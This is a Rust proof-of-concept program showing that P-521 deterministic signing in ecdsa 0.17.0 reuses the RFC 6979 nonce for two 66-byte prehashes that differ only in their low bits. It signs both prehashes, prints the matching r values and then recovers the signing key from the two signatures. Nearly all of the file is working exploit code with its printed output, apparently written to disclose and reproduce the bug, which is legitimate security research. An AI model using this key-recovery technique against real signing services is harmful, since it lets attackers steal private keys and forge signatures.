//! PoC: ECDSA/P-521 deterministic signing in ecdsa 0.17.0 reuses the RFC 6979 nonce across
//! distinct 66-byte prehashes that agree in their leftmost 521 bits, because the message
//! representative z is formed from the LOW 521 bits while k is derived from the LEFTMOST 521 bits.
use p521::Scalar;
use p521::ecdsa::{SigningKey, Signature, signature::hazmat::{PrehashSigner, PrehashVerifier}};
use elliptic_curve::{ops::Reduce, ff::{Field, PrimeField}, bigint::U576};

fn hex(b: &[u8]) -> String { b.iter().map(|x| format!("{:02x}", x)).collect() }

/// Replicates ecdsa-0.17.0 `hazmat::bytes2scalar` (private): truncate to 66 bytes, keep low 521 bits, reduce mod n.
fn z_as_signed(prehash: &[u8]) -> Scalar {
    let b = &prehash[..prehash.len().min(66)];
    <Scalar as Reduce<U576>>::reduce(&U576::from_be_slice_truncated(b, 521))
}
/// RFC 6979 / FIPS 186 bits2int: leftmost 521 bits.
fn z_rfc(prehash: &[u8]) -> Scalar {
    let u = U576::from_be_slice_truncated(&prehash[..66], 528) >> 7;
    <Scalar as Reduce<U576>>::reduce(&u)
}

fn main() {
    let mut d = [0u8; 66];
    for i in 0..66 { d[i] = (i as u8).wrapping_mul(73).wrapping_add(5); }
    d[0] = 0; // < 2^520 < n
    let sk = SigningKey::from_bytes(&d.into()).expect("valid key");
    let vk = *sk.verifying_key();

    // Two distinct 528-bit prehashes whose leftmost 521 bits agree (they differ in the last bit).
    let h1 = [0x42u8; 66];
    let mut h2 = h1; h2[65] ^= 0x01;
    println!("prehash1 = {}", hex(&h1));
    println!("prehash2 = {}", hex(&h2));
    println!("RFC bits2int(h1) == bits2int(h2): {}", z_rfc(&h1) == z_rfc(&h2));
    println!("signer z(h1) == z(h2):            {}", z_as_signed(&h1) == z_as_signed(&h2));

    let s1: Signature = sk.sign_prehash(&h1).unwrap();
    let s2: Signature = sk.sign_prehash(&h2).unwrap();
    println!("sig1.r = {}", hex(&s1.r().to_repr()));
    println!("SIG1_FULL r={} s={}", hex(&s1.r().to_repr()), hex(&s1.s().to_repr()));
    println!("sig2.r = {}", hex(&s2.r().to_repr()));
    println!("NONCE REUSED (r1 == r2): {}", s1.r() == s2.r());
    println!("library verify(h1,sig1)={} verify(h2,sig2)={} cross verify(h2,sig1)={}",
        vk.verify_prehash(&h1, &s1).is_ok(), vk.verify_prehash(&h2, &s2).is_ok(), vk.verify_prehash(&h2, &s1).is_ok());

    // Key recovery from two signatures sharing k:  k = (z1 - z2)/(s1 - s2),  d = (s1*k - z1)/r
    let (z1, z2) = (z_as_signed(&h1), z_as_signed(&h2));
    let (r1, s1s) = s1.split_scalars(); let (_r2, s2s) = s2.split_scalars();
    let (r1, s1s, s2s) = (*r1, *s1s, *s2s);
    let mut recovered = false;
    for (sa, sb, tag) in [(s1s, s2s, "(s1,s2)"), (s1s, -s2s, "(s1,-s2)"), (-s1s, s2s, "(-s1,s2)")] {
        let diff = sa - sb; if bool::from(diff.is_zero()) { continue; }
        let k = (z1 - z2) * diff.invert().unwrap();
        let dr = (sa * k - z1) * r1.invert().unwrap();
        if dr.to_repr() == sk.to_bytes() {
            println!("PRIVATE KEY RECOVERED via {}: d = {}", tag, hex(&dr.to_repr()));
            recovered = true; break;
        }
    }
    if !recovered { println!("key recovery FAILED"); }

    // Control: SHA-512-sized (64-byte) prehashes are zero-padded on both paths; no reuse expected.
    let g1 = [0x42u8; 64]; let mut g2 = g1; g2[63] ^= 1;
    let t1: Signature = sk.sign_prehash(&g1).unwrap(); let t2: Signature = sk.sign_prehash(&g2).unwrap();
    println!("control: 64-byte prehashes share r: {}", t1.r() == t2.r());
    // How many distinct 66-byte prehashes collapse onto one nonce? 2^7 = 128 (the masked bits).
    let mut rs = std::collections::HashSet::new();
    for low in 0u8..128 { let mut h = [0x42u8; 66]; h[65] = (h[65] & 0x80) | low; let s: Signature = sk.sign_prehash(&h).unwrap(); rs.insert(s.r().to_repr()); }
    println!("distinct r over the 128 prehashes sharing the top 521 bits: {}", rs.len());
}
